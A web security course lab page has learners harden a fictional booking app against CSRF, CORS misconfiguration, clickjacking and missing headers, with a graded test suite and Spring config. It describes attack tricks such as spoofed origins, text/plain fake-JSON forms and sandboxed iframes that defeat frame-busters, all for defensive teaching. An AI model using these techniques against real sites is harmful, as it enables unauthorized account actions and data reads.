  <p><strong>Ethics &amp; safety rule:</strong> Every attack simulation in this lab runs strictly in-process inside Node.js or against your own local loopback server at <code>127.0.0.1</code>. Never test CSRF forms, CORS probes, framing pages, or header scans against websites or APIs you do not own or have written authorization to test.</p>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-5-lab-a1.webp" alt="Illustration of the four-pillar Chapter 5 Browser Shield fortress: multi-layer CSRF token checkpoint, exact-match CORS origin gate blocking reflections and null origins, route-aware clickjacking shutter blocking invisible overlays while opening a narrow trusted partner slot, and an armored HTTP security headers canopy."></p>
<p>The diagram above shows how the four shields interlock: CSRF defense verifies intent on state changes, CORS controls cross-origin reads, framing directives protect user clicks, and baseline security headers harden transport, MIME parsing, referrer privacy, and caching on every response.</p>

<div class="lz-map">
  <div class="lz-node">
    <span class="lz-badge">1</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 1 · CSRF defense (Lesson 5.1 · Tests #1–#3)</div>
      <div class="lz-nsub">Ban state-changing GET, block <code>text/plain</code> fake JSON, harden <code>__Host-sid</code> with <code>SameSite=Lax</code>, enforce <code>Sec-Fetch-Site</code> + exact <code>Origin</code> + HMAC-signed double-submit token checked with <code>timingSafeEqual</code>.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">2</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 2 · CORS policy (Lesson 5.2 · Tests #4–#5)</div>
      <div class="lz-nsub">Replace Origin reflection, <code>Origin: null</code>, and loose prefix/regex checks with an exact <code>Set</code> allowlist + <code>Vary: Origin</code>; separate public <code>*</code> (no credentials) from strict private preflight <code>OPTIONS</code>.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">3</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 3 · Clickjacking &amp; framing (Lesson 5.3 · Tests #6–#7)</div>
      <div class="lz-nsub">Lock sensitive pages with <code>CSP: frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> + <code>Sec-Fetch-Dest: iframe</code> rejection, while opening <code>/embed/room-schedule</code> strictly to trusted partners.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">4</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 4 · Security headers checklist (Lesson 5.4 · Tests #8–#10)</div>
      <div class="lz-nsub">Send HSTS only on HTTPS, remove <code>X-Powered-By</code>/<code>Server</code>, set <code>X-XSS-Protection: 0</code>, enforce <code>nosniff</code> + safe attachment download, tighten <code>Referrer-Policy: no-referrer</code> on reset links, and preserve headers on <code>404</code>.</div>
    </div>
  </div>
</div>

<h3>Lab requirements (in order)</h3>
<p>All lab files live in <code>chay/sec-5-5-lab/</code> and run on Node.js 22+ with zero external packages. Create your own file <code>chay/sec-5-5-lab/my-fix.mjs</code> that exports <code>createHardenedBrowserShieldApp</code>, <code>signCsrfToken</code>, <code>verifyCsrfToken</code>, and <code>timingSafeStringEqual</code>, then satisfy all 10 numbered requirements below:</p>

<ol>
  <li><strong>Ban GET state changes &amp; harden the session cookie (Test #1):</strong> Reject <code>GET /api/bookings/cancel</code> with <code>405 Method Not Allowed</code> (keep the booking <code>ACTIVE</code>) and move cancellation to <code>POST /api/bookings/cancel</code>. Issue <code>__Host-sid=&lt;sid&gt;; Path=/; HttpOnly; Secure; SameSite=Lax</code> on login.</li>
  <li><strong>Block fake-JSON <code>text/plain</code> forms (Test #2):</strong> On every state-changing JSON route, parse the normalized media type of <code>Content-Type</code> and reject anything other than <code>application/json</code> with <code>415 Unsupported Media Type</code> — stopping <code>&lt;form method="POST" enctype="text/plain"&gt;</code>.</li>
  <li><strong>Close the <code>same-site</code> blind spot with multi-layer CSRF checks (Test #3):</strong> Issue an HMAC-SHA256 CSRF token bound to the session ID (<code>nonce.mac</code>) in both the JSON response body of <code>/api/login</code> / <code>/api/csrf-token</code> and a host-only <code>__Host-csrf</code> cookie (<code>Path=/; HttpOnly; Secure; SameSite=Lax</code>). Because <code>__Host-csrf</code> is host-only to <code>api.labflow.vn</code>, <code>document.cookie</code> on the SPA at <code>app.labflow.vn</code> cannot see it — the SPA reads the token from the JSON body and sends it back in the <code>X-CSRF-Token</code> header, while the cookie simply travels along as the second half of the double-submit pair (JavaScript never needs to read the cookie, so setting or omitting <code>HttpOnly</code> is secondary). On every mutation, reject <code>Sec-Fetch-Site: cross-site</code>, verify <code>Origin</code> (or <code>Referer</code> origin fallback) against the exact allowlist <code>https://app.labflow.vn</code> (blocking compromised sibling subdomains like <code>https://blog.labflow.vn</code>), and compare cookie/header tokens and HMAC signatures using <code>crypto.timingSafeEqual</code> (checking byte length first).</li>
  <li><strong>Enforce exact-match private CORS with <code>Vary: Origin</code> (Test #4):</strong> On private routes such as <code>GET /api/me/bookings</code>, allow only origins present in <code>new Set([&apos;https://app.labflow.vn&apos;])</code>. Never reflect arbitrary origins, <code>Origin: null</code>, prefix spoofs (<code>https://app.labflow.vn.evil.com</code>), unescaped regex dots (<code>https://appXlabflow.vn</code>), or plaintext <code>http://</code>. Always send <code>Vary: Origin</code>.</li>
  <li><strong>Separate public CORS from strict preflight <code>OPTIONS</code> (Test #5):</strong> On public <code>GET /api/public/rooms</code>, send <code>Access-Control-Allow-Origin: *</code> with <strong>no</strong> <code>Access-Control-Allow-Credentials</code>. On preflight <code>OPTIONS</code>, reject unknown origins with <code>403</code>, reject disallowed methods such as <code>PATCH</code> with <code>405</code>, reject unlisted request headers with <code>403</code>, and respond <code>204</code> only for allowed origins/methods/headers with <code>Access-Control-Max-Age: 600</code> and full <code>Vary</code> headers.</li>
  <li><strong>Lock sensitive pages against Clickjacking (Test #6):</strong> On <code>GET /account/security</code> (and all default routes), return both <code>Content-Security-Policy</code> containing <code>frame-ancestors &apos;none&apos;</code> and <code>X-Frame-Options: DENY</code>. Also reject requests carrying <code>Sec-Fetch-Dest: iframe</code> to <code>/account/security</code> or <code>/api/bookings/transfer</code> with <code>403</code>.</li>
  <li><strong>Isolate the partner embed widget policy (Test #7):</strong> On read-only <code>GET /embed/room-schedule</code>, return <code>frame-ancestors &apos;self&apos; https://app.labflow.vn https://portal.fptu-club.vn</code> without wildcard <code>*</code> and without deprecated <code>X-Frame-Options: ALLOW-FROM</code> (and without <code>X-Frame-Options: DENY</code>, so partner framing works as intended).</li>
  <li><strong>Harden HSTS and remove technology banners (Test #8):</strong> Strip <code>X-Powered-By</code> and <code>Server</code> completely, set <code>X-XSS-Protection: 0</code>, and send <code>Strict-Transport-Security: max-age=31536000; includeSubDomains</code> <strong>only</strong> when <code>isHttps === true</code> (omit on plain HTTP per RFC 6797).</li>
  <li><strong>Stop MIME sniffing on downloads &amp; stop token leaks via <code>Referer</code> (Test #9):</strong> On <code>GET /files/receipt</code>, send <code>X-Content-Type-Options: nosniff</code>, downgrade active types or extensions (<code>HTML</code>, <code>SVG</code>, <code>JS</code>, <code>XML</code>) to <code>application/octet-stream</code>, and force <code>Content-Disposition: attachment; filename="..."</code>. On <code>GET /auth/reset-password</code>, tighten to <code>Referrer-Policy: no-referrer</code> and <code>Cache-Control: no-store</code>.</li>
  <li><strong>Apply full header armor consistently — including <code>404</code> (Test #10):</strong> Return <code>Permissions-Policy: camera=(), microphone=(), geolocation=()</code>, <code>Cross-Origin-Opener-Policy: same-origin</code>, <code>Cross-Origin-Resource-Policy: same-origin</code> (or <code>cross-origin</code> on public/embed routes), <code>Cache-Control: no-store</code> on sensitive endpoints, and ensure <code>404 Not Found</code> keeps the full header set rather than dropping it.</li>
</ol>

<h3>Starter code — run it and watch all 10 browser-layer flaws break LabFlow</h3>
<p>Before writing any fix, run the deliberately vulnerable starter file <code>chay/sec-5-5-lab/01-starter-lo-hong.mjs</code> to see every attack succeed with your own eyes. Notice that the app runs its HTTP router directly inside Node.js memory so the script executes identically on macOS, Windows, Linux, and restricted CI runners with zero open network ports required.</p>

<pre><code class="language-bash">node chay/sec-5-5-lab/01-starter-lo-hong.mjs</code></pre>

<div class="out">=== LAB 5 STARTER — KICH BAN TAN CONG TREN BAN LOI ===
[1] CSRF GET huy lich: status=200, bk-101.status=CANCELLED
[2] CSRF text/plain gia JSON: status=200, bk-102.owner=attacker@evil.example
[3] CORS phan chieu: evil-prefix ACAO=https://app.labflow.vn.evil.com ACAC=true | null ACAO=null Vary=THIEU
[4] Preflight mo toang: status=204, ACAO=https://evil-promo.example, Methods=GET, POST, PUT, PATCH, DELETE, OPTIONS
[5] Framing: /account/security XFO=THIEU CSP=THIEU | /embed CSP=THIEU
[6] Headers ban loi: X-Powered-By=Express 4.19.2 | HSTS=THIEU | nosniff=THIEU | receipt-CT=image/svg+xml
[7] Reset &amp; 404: reset Referrer-Policy=THIEU Cache=THIEU | 404 nosniff=THIEU</div>

<p>Every single line above represents a real, exploitable failure:</p>
<ul>
  <li><strong>Lines [1]–[2]:</strong> An attacker cancelled booking <code>bk-101</code> via a plain <code>GET</code> request and hijacked ownership of <code>bk-102</code> to <code>attacker@evil.example</code> using a <code>text/plain</code> form body pretending to be JSON.</li>
  <li><strong>Lines [3]–[4]:</strong> The private bookings endpoint reflected both <code>https://app.labflow.vn.evil.com</code> and <code>Origin: null</code> with <code>Access-Control-Allow-Credentials: true</code> and omitted <code>Vary: Origin</code>; meanwhile <code>OPTIONS</code> blessed <code>PATCH</code> for an attacker domain.</li>
  <li><strong>Line [5]:</strong> Both <code>/account/security</code> and <code>/embed/room-schedule</code> lacked framing defenses, leaving the security page relying on a JavaScript frame-buster that <code>&lt;iframe sandbox="allow-forms"&gt;</code> disables effortlessly.</li>
  <li><strong>Lines [6]–[7]:</strong> The server leaked <code>Express 4.19.2</code>, omitted HSTS and <code>nosniff</code>, echoed attacker-declared <code>image/svg+xml</code> on a receipt download, omitted <code>Referrer-Policy</code> and <code>Cache-Control: no-store</code> on the password-reset page, and stripped every security header on <code>404</code>.</li>
</ul>

<div class="callout ok">
  <p><strong>Quick syntax note (JavaScript used in this lab):</strong></p>
  <ul>
    <li><code>new URL(url, &apos;https://api.labflow.vn&apos;)</code> safely parses relative paths like <code>/files/receipt?name=evil.svg</code> into <code>.pathname</code> and <code>.searchParams</code> without hand-rolled string splitting.</li>
    <li><code>crypto.timingSafeEqual(bufA, bufB)</code> compares two equal-length <code>Buffer</code> objects in constant time — it throws a <code>RangeError</code> if lengths differ, so always check <code>bufA.length !== bufB.length</code> first.</li>
    <li><code>import.meta.url === pathToFileURL(process.argv[1]).href</code> detects whether a file is run directly (<code>node file.mjs</code>) versus imported by a test file, working cleanly on both macOS/Linux and Windows paths.</li>
  </ul>
</div>

<h3>Three-tier hints — reveal one level at a time only when stuck</h3>
<p>Try implementing <code>my-fix.mjs</code> first using the starter code and your notes from Lessons 5.1–5.4. Follow the three progressive tiers below if you hit a blocker.</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">Tier 1 · Architecture</span>
    <span class="lz-t">Centralize headers first, then guard each boundary</span>
    <span class="lz-d">Build one helper <code>buildBaseHeaders(opts)</code> and call it on every single return branch — including <code>OPTIONS</code>, <code>401</code>, <code>403</code>, <code>404</code>, and <code>405</code>. Only after every response wears the base armor should you layer CSRF, CORS, and route-specific framing flags.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Tier 2 · Check order</span>
    <span class="lz-t">Fail closed from cheapest check to cryptographic check</span>
    <span class="lz-d">For mutations: check <code>Content-Type === &apos;application/json&apos;</code> (<code>415</code>) → reject <code>Sec-Fetch-Site: cross-site</code> (<code>403</code>) → check exact <code>Origin</code> in <code>ALLOWED_CORS_ORIGINS</code> (<code>403</code>) → compare <code>__Host-csrf</code> cookie with <code>X-CSRF-Token</code> header and verify HMAC via <code>timingSafeEqual</code> (<code>403</code>).</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Tier 3 · Edge cases</span>
    <span class="lz-t">Watch the 4 subtle details tests check</span>
    <span class="lz-d">(1) Omit <code>X-Frame-Options</code> on <code>/embed/room-schedule</code> so <code>frame-ancestors</code> allows partner framing cleanly. (2) Omit HSTS when <code>isHttps === false</code>. (3) Set <code>Vary: Origin</code> even when rejecting a foreign origin. (4) Check both MIME type AND file extension in <code>safeDownloadContentType</code>.</span>
  </div>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — Assuming strict CORS replaces CSRF protection, or trusting <code>SameSite=Lax</code> alone.</strong> Even when your CORS policy blocks <code>https://evil-promo.example</code> from reading the response, a browser still dispatches a cross-site simple <code>POST</code> (<code>application/x-www-form-urlencoded</code> or <code>text/plain</code>) without a preflight — CORS only hides the reply after the request has already hit the server. Because our hardened cookie explicitly sets <code>SameSite=Lax</code>, browsers withhold it on cross-site <code>POST</code>s, but cookies <em>are</em> still attached whenever a cookie uses <code>SameSite=None</code>, is a legacy cookie without explicit <code>SameSite</code>, or the request comes from a same-site sibling subdomain like <code>https://blog.labflow.vn</code> (same-site, cross-origin). That is why CORS protects cross-origin <em>reads</em> while <code>SameSite</code> + CSRF tokens + exact <code>Origin</code> checks are the real defense for cross-origin <em>writes</em>.</p>
</div>

<h3>Grading rubric (10.0 points total — mapped 1-to-1 to the test suite)</h3>
<p>Every row below corresponds to one automated test in <code>chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code>. To grade your own <code>my-fix.mjs</code>, update the <code>import</code> block on lines 7–12 of <code>03-bo-test-cham-diem.mjs</code> (specifically line 12):</p>

<pre><code class="language-javascript">// chay/sec-5-5-lab/03-bo-test-cham-diem.mjs (lines 7–12)
import {
  createHardenedBrowserShieldApp,
  signCsrfToken,
  verifyCsrfToken,
  timingSafeStringEqual,
} from &apos;./my-fix.mjs&apos;; // switch from &apos;./02-loi-giai-va-chuan.mjs&apos;</code></pre>

<p>Then run <code>node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> (Node.js&apos;s built-in test runner). In the output, each <code>✔</code> line is a passing test with its runtime in milliseconds, <code>✖</code> marks a failed assertion with the mismatch details, and the <code>ℹ</code> lines at the bottom summarize the totals (<code>tests</code>, <code>pass</code>, <code>fail</code>, <code>duration_ms</code>). Aim for a clean <strong>10/10</strong> with zero skipped tests.</p>

<table>
  <thead>
    <tr><th>Test</th><th>Pillar &amp; Lesson</th><th>Verification criteria</th><th>Points</th></tr>
  </thead>
  <tbody>
    <tr><td>#1</td><td>CSRF · 5.1</td><td><code>__Host-sid</code> has <code>HttpOnly; Secure; SameSite=Lax</code>; <code>GET /api/bookings/cancel</code> returns <code>405</code>; cross-site fake form blocked.</td><td>1.0</td></tr>
    <tr><td>#2</td><td>CSRF · 5.1</td><td><code>POST /api/bookings/transfer</code> with <code>Content-Type: text/plain</code> rejected with <code>415</code>; booking owner unchanged.</td><td>1.0</td></tr>
    <tr><td>#3</td><td>CSRF · 5.1</td><td>Same-site sibling subdomain (<code>blog.labflow.vn</code>) and forged HMAC token rejected with <code>403</code>; constant-time check works; valid SPA JSON + token succeeds with <code>200</code>.</td><td>1.0</td></tr>
    <tr><td>#4</td><td>CORS · 5.2</td><td>Private <code>/api/me/bookings</code> rejects arbitrary origin, <code>null</code>, prefix spoof, unescaped dot, and <code>http://</code> while keeping <code>Vary: Origin</code>; exact origin gets <code>Allow-Origin</code> + <code>Allow-Credentials: true</code>.</td><td>1.0</td></tr>
    <tr><td>#5</td><td>CORS · 5.2</td><td>Public <code>/api/public/rooms</code> returns <code>*</code> without credentials; <code>OPTIONS</code> denies unknown origin (<code>403</code>) and unlisted method <code>PATCH</code> (<code>405</code>), and approves valid preflight (<code>204</code> + <code>Max-Age: 600</code>).</td><td>1.0</td></tr>
    <tr><td>#6</td><td>Clickjacking · 5.3</td><td><code>/account/security</code> sends <code>X-Frame-Options: DENY</code> and <code>CSP: frame-ancestors &apos;none&apos;</code>; <code>Sec-Fetch-Dest: iframe</code> returns <code>403</code>.</td><td>1.0</td></tr>
    <tr><td>#7</td><td>Clickjacking · 5.3</td><td><code>/embed/room-schedule</code> sends <code>frame-ancestors &apos;self&apos; https://app.labflow.vn https://portal.fptu-club.vn</code> without <code>*</code> and without deprecated <code>X-Frame-Options: ALLOW-FROM</code>.</td><td>1.0</td></tr>
    <tr><td>#8</td><td>Headers · 5.4</td><td>HSTS sent when <code>isHttps === true</code> and omitted on plain HTTP; <code>X-Powered-By</code> and <code>Server</code> absent; <code>X-XSS-Protection: 0</code>.</td><td>1.0</td></tr>
    <tr><td>#9</td><td>Headers · 5.4</td><td><code>/files/receipt</code> downgrades active SVG/HTML to <code>application/octet-stream</code> with <code>nosniff</code> and <code>attachment</code>; <code>/auth/reset-password</code> sets <code>Referrer-Policy: no-referrer</code> and <code>Cache-Control: no-store</code>.</td><td>1.0</td></tr>
    <tr><td>#10</td><td>Headers · 5.4</td><td><code>Permissions-Policy</code>, <code>COOP</code>, <code>CORP</code>, and <code>Cache-Control: no-store</code> set accurately; <code>404</code> responses retain full header armor.</td><td>1.0</td></tr>
    <tr><td colspan="3"><strong>Total</strong></td><td><strong>10.0</strong></td></tr>
  </tbody>
</table>

<h3>Over in Spring Boot / Java: the same four browser shields in one sprint</h3>
<p>If your team builds LabFlow in Spring Boot 3 with Spring Security 6, the security model is identical — only the wiring changes. Notice how cleanly Spring Security splits framing rules by route using two <code>SecurityFilterChain</code> beans ordered with <code>@Order</code> (this snippet is illustrative and does not execute in the Node.js lab; it implements the same behavior as our hardened LabFlow app):</p>

<pre><code class="language-java">// Illustrative Spring Boot 3 / Spring Security 6 config (not executed in the Node.js lab)
@Configuration
@EnableWebSecurity
public class BrowserShieldSecurityConfig {

    // Chain 1: Read-only partner embed widget with narrow frame-ancestors whitelist
    @Bean
    @Order(1)
    SecurityFilterChain embedWidgetChain(HttpSecurity http) throws Exception {
        return http
            .securityMatcher("/embed/room-schedule")
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.disable())
                .contentSecurityPolicy(csp -&gt; csp.policyDirectives(
                    "default-src &apos;self&apos;; object-src &apos;none&apos;; base-uri &apos;self&apos;; "
                    + "frame-ancestors &apos;self&apos; https://app.labflow.vn https://portal.fptu-club.vn"))
                .contentTypeOptions(Customizer.withDefaults())
                .referrerPolicy(ref -&gt; ref.policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
            )
            .authorizeHttpRequests(auth -&gt; auth.anyRequest().permitAll())
            .build();
    }

    // Chain 2: Main API &amp; sensitive pages (CSRF + exact CORS + DENY framing + HSTS)
    @Bean
    @Order(2)
    SecurityFilterChain mainAppChain(HttpSecurity http) throws Exception {
        return http
            .cors(Customizer.withDefaults())
            .csrf(csrf -&gt; csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler())
            )
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.deny())
                .contentSecurityPolicy(csp -&gt; csp.policyDirectives(
                    "default-src &apos;self&apos;; object-src &apos;none&apos;; base-uri &apos;self&apos;; frame-ancestors &apos;none&apos;"))
                .httpStrictTransportSecurity(hsts -&gt; hsts
                    .includeSubDomains(true)
                    .maxAgeInSeconds(31536000))
                .contentTypeOptions(Customizer.withDefaults())
                .referrerPolicy(ref -&gt; ref.policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
                .xssProtection(xss -&gt; xss.headerValue(XXssProtectionHeaderWriter.HeaderValue.DISABLED))
                .addHeaderWriter(new StaticHeadersWriter(
                    "Permissions-Policy", "camera=(), microphone=(), geolocation=()"))
            )
            // Note: .authorizeHttpRequests(...) is omitted here — this snippet only illustrates
            // browser-layer headers/CSRF/CORS, not a complete authentication/authorization config
            .build();
    }

    @Bean
    CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration cfg = new CorsConfiguration();
        cfg.setAllowedOrigins(List.of("https://app.labflow.vn")); // exact match, never "*"
        cfg.setAllowedMethods(List.of("GET", "POST", "DELETE"));
        cfg.setAllowedHeaders(List.of("Content-Type", "X-XSRF-TOKEN")); // Spring default CSRF header
        cfg.setAllowCredentials(true);
        cfg.setMaxAge(600L);

        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/api/me/**", cfg);
        source.registerCorsConfiguration("/api/bookings/**", cfg);
        return source;
    }
}</code></pre>

<div class="callout ok">
  <p><strong>Quick Java &amp; Spring Security guide:</strong></p>
  <ul>
    <li><code>@Configuration</code> marks a class that supplies Spring components, <code>@Bean</code> registers each method&apos;s return value in the Spring container, and <code>headers -&gt; headers...</code> is a Java lambda configuring Spring Security 6&apos;s typed builder DSL.</li>
    <li><code>@Order(1)</code> vs <code>@Order(2)</code> controls filter-chain priority: Spring checks <code>@Order(1)</code> first so <code>/embed/room-schedule</code> matches its narrow partner <code>frame-ancestors</code> rule before falling through to the default catch-all chain <code>@Order(2)</code>.</li>
    <li><strong>Why <code>X-XSRF-TOKEN</code> instead of <code>X-CSRF-Token</code>?</strong> <code>X-XSRF-TOKEN</code> is simply Spring Security&apos;s default header name (matching its <code>XSRF-TOKEN</code> cookie), whereas our Node.js lab chose <code>X-CSRF-Token</code>. You can rename Spring&apos;s header (e.g., via <code>setHeaderName("X-CSRF-Token")</code>) — both setups enforce the exact same defense.</li>
    <li><strong><code>SpaCsrfTokenRequestHandler</code> is not built in:</strong> As introduced in Lesson 5.1, you must copy this ~15-line custom handler class from the official Spring Security 6 SPA documentation (and pair it with a filter to resolve deferred CSRF tokens).</li>
    <li><strong>Why <code>mainAppChain</code> has no <code>authorizeHttpRequests</code>:</strong> This snippet is a focused illustration of the browser-layer header, CORS, and CSRF wiring — not a complete production security config. In a real Spring app, add your <code>authorizeHttpRequests(...)</code> access rules and, when behind Nginx TLS termination, enable <code>server.forward-headers-strategy=framework</code> so Spring detects HTTPS and emits HSTS.</li>
  </ul>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — The two Spring Boot shortcuts that silently reopen Chapter 5 holes.</strong> First, writing <code>.csrf(csrf -&gt; csrf.disable())</code> while still authenticating browser users with session cookies disables CSRF protection entirely (only disable CSRF when the endpoint uses non-cookie tokens such as <code>Authorization: Bearer</code>). Second, replacing <code>setAllowedOrigins(List.of("*"))</code> with <code>setAllowedOriginPatterns(List.of("*"))</code> alongside <code>setAllowCredentials(true)</code> bypasses Spring&apos;s startup guard and reflects every attacker Origin with credentials!</p>
</div>

<h3>Real-world lens: historical incidents, "what if" traps, and how teams work</h3>
<p>Every requirement in this lab exists because real applications were hit when one of these four browser shields was missing:</p>
<ul>
  <li><strong>CSRF in the wild (Lesson 5.1):</strong> Dave Goldsmith (Matasano Security) disclosed a Netflix CSRF flaw in October 2006; researchers documented Gmail filter-creation CSRF in 2007; and William Zeller &amp; Edward W. Felten (Princeton University, 2008) demonstrated YouTube CSRF in their landmark study — directly motivating Barth, Jackson &amp; Mitchell (Stanford, 2008) to propose the <code>Origin</code> header.</li>
  <li><strong>CORS misconfigurations at scale (Lesson 5.2):</strong> James Kettle (PortSwigger Research, 2016) showed how Origin reflection and <code>Origin: null</code> exposed sensitive user data on bug-bounty targets including cryptocurrency exchanges, and Jianjun Chen et al. (NDSS 2018) measured widespread Origin-reflection and regex-dot mistakes across live websites.</li>
  <li><strong>Clickjacking history (Lesson 5.3):</strong> Robert Hansen and Jeremiah Grossman coined "clickjacking" in 2008 with the Adobe Flash Settings Manager exploit (<code>CVE-2008-4503</code>), followed by the Twitter "Don&apos;t Click" worm in February 2009 and Facebook Likejacking campaigns in 2010.</li>
  <li><strong>Protocol downgrade &amp; HSTS (Lesson 5.4):</strong> Moxie Marlinspike demonstrated <code>sslstrip</code> at Black Hat DC in February 2009, proving that a 301 redirect alone cannot stop an attacker on public Wi-Fi from intercepting the very first plain HTTP request — leading directly to RFC 6797 (HSTS) in November 2012.</li>
</ul>

<div class="note-ct">
  <p><strong>Lessons from a real student production project:</strong> Two bugs recorded in the internal incident log of a live student-built web application map directly onto this lab. First (14/11/2026, caught during a lab audit on MinIO before any production exploitation was observed): two presigned R2 upload routes signed the client-declared <code>Content-Type</code> directly, allowing active HTML/SVG/JS files onto the shared media bucket; the fix routed all uploads through <code>safePresignContentType()</code> to downgrade active types and extensions to <code>application/octet-stream</code> (exactly what our <code>safeDownloadContentType</code> helper models in Test #9). Second (15/11/2026, caught during code review): an internal role endpoint compared a secret header token with plain <code>===</code> instead of <code>crypto.timingSafeEqual</code> after checking byte length — the exact constant-time habit enforced by our <code>timingSafeStringEqual</code> helper in Test #3.</p>
</div>

<p><strong>What if…</strong></p>
<ul>
  <li><em>What if your Express app runs behind Nginx on a VPS and both set CORS or security headers?</em> Browsers can receive duplicate <code>Access-Control-Allow-Origin</code> values and immediately reject legitimate requests. Pick a single owner per header layer (see <a href="/courses/nginx">the Nginx course</a> and Lesson 5.4&apos;s responsibility split).</li>
  <li><em>What if you enable <code>HSTS</code> with <code>includeSubDomains; preload</code> on day one?</em> Any legacy HTTP-only subdomain (such as a staging panel or old student tool) immediately becomes unreachable in modern browsers until it gets valid HTTPS, and removing a domain from the browser preload list takes months. Roll out gradually: short <code>max-age</code> first, then 1 year, then <code>includeSubDomains</code>.</li>
  <li><em>What if your login page uses a Google OAuth popup while <code>Cross-Origin-Opener-Policy: same-origin</code> is active globally?</em> COOP is a <strong>per-document</strong> policy, and the policy of the <strong>page that opens the popup</strong> (the SPA page or route containing the OAuth login button) is what decides whether <code>window.opener</code> gets severed — relaxing COOP only on a backend callback route on <code>api.labflow.vn</code> will not save <code>window.opener</code>. Set <code>Cross-Origin-Opener-Policy: same-origin-allow-popups</code> on the SPA page (or login-button route) that launches the popup, while keeping <code>same-origin</code> on other sensitive documents.</li>
</ul>

<table>
  <thead>
    <tr><th>Incomplete fix (common mistake)</th><th>Why it still fails</th><th>Production-grade fix</th></tr>
  </thead>
  <tbody>
    <tr><td>Relying only on <code>SameSite=Lax</code> cookie</td><td>Same-site sibling subdomain XSS and state-changing <code>GET</code> routes still slip through (plus Chrome&apos;s 2-minute Lax+POST window only if a cookie omits explicit <code>SameSite</code> and relies on Chrome&apos;s default Lax)</td><td>Combine <code>__Host-sid; SameSite=Lax</code> + <code>Content-Type: application/json</code> + <code>Sec-Fetch-Site</code> + exact <code>Origin</code> + HMAC CSRF token</td></tr>
    <tr><td>Express <code>cors({ origin: true, credentials: true })</code></td><td>Reflects every attacker&apos;s <code>Origin</code> header verbatim with cookies allowed</td><td>Validate against an exact <code>Set</code> allowlist of origins and always send <code>Vary: Origin</code></td></tr>
    <tr><td>JS frame-buster <code>if (top !== self)</code></td><td>Disabled immediately by <code>&lt;iframe sandbox="allow-forms"&gt;</code></td><td>Send HTTP headers <code>CSP: frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> (+ <code>Sec-Fetch-Dest</code> check)</td></tr>
    <tr><td>Nginx <code>add_header</code> inside <code>server {}</code> without <code>always</code></td><td>Dropped on <code>404</code>/<code>500</code> and wiped out whenever a nested <code>location {}</code> adds any header of its own</td><td>Put shared headers in a snippet included in every <code>location</code> with the <code>always</code> keyword, and test <code>404</code> in CI</td></tr>
    <tr><td>Setting <code>X-XSS-Protection: 1; mode=block</code></td><td>Deprecated legacy filter; can introduce side-channel leaks in old browsers</td><td>Set <code>X-XSS-Protection: 0</code> and rely on strict <code>Content-Security-Policy</code> (Lesson 2.4)</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — Passing header checks on <code>200 OK</code> while <code>404</code> and <code>500</code> go out naked.</strong> In Nginx, <code>add_header</code> only applies to a fixed list of status codes (such as 200, 204, 301, 302) unless you append the keyword <code>always</code>. Even worse, adding a single <code>add_header Cache-Control</code> inside a child <code>location</code> block silently discards every parent <code>add_header</code> inherited from <code>server</code>. That is why Test #10 specifically probes a nonexistent route and checks <code>404</code> headers.</p>
</div>

<h4>How engineering teams do this at work</h4>
<p>In production teams, browser-layer security is split cleanly between infrastructure and application code, then locked into CI so nobody can regress it accidentally:</p>
<ol>
  <li><strong>Clear ownership matrix:</strong> Nginx/reverse proxy owns TLS termination, HTTP→HTTPS <code>301</code>, HSTS (with <code>always</code>), and stripping <code>Server</code>; the application owns CSRF tokens, session cookies, exact-origin CORS, route-specific <code>frame-ancestors</code>, and <code>Cache-Control: no-store</code> on private endpoints.</li>
  <li><strong>Automated regression suite on every PR:</strong> Unit and integration tests (like <code>03-bo-test-cham-diem.mjs</code>) assert exact response headers on both <code>200</code> and <code>404</code>, reject spoofed CORS origins, and verify CSRF blocks on every state-changing endpoint (<a href="/courses/testing">Testing course</a>, <a href="/courses/devsecops">DevSecOps course</a>).</li>
  <li><strong>Post-deploy smoke check:</strong> After deploying to staging or production, a pipeline job runs <code>curl -sI</code> against key endpoints (home, private API, embed route, file download, 404) and fails the release if any mandatory header disappears — a pattern we will automate further in <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Lesson 10.1</a> and <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>.</li>
</ol>

<h4>What interviewers will ask</h4>
<ul>
  <li><strong>Q1: "We already configured a strict CORS allowlist on our API. Why do we still need CSRF tokens?"</strong><br><em>Short answer:</em> CORS only stops a malicious page from <em>reading</em> the response; the browser still dispatches simple requests (such as HTML forms or <code>text/plain</code> POSTs) straight to the server without a preflight. Cookies still ride along whenever the cookie uses <code>SameSite=None</code>, is a legacy cookie without explicit <code>SameSite</code>, or the request originates from a compromised same-site sibling subdomain (like <code>blog.labflow.vn</code>) where <code>SameSite=Lax</code> still attaches cookies. Therefore CORS is never a CSRF boundary — <code>SameSite</code> + CSRF tokens + exact <code>Origin</code> checks (plus JSON enforcement) are the real defense for unwanted <em>writes</em>, while CORS blocks unwanted <em>reads</em>.</li>
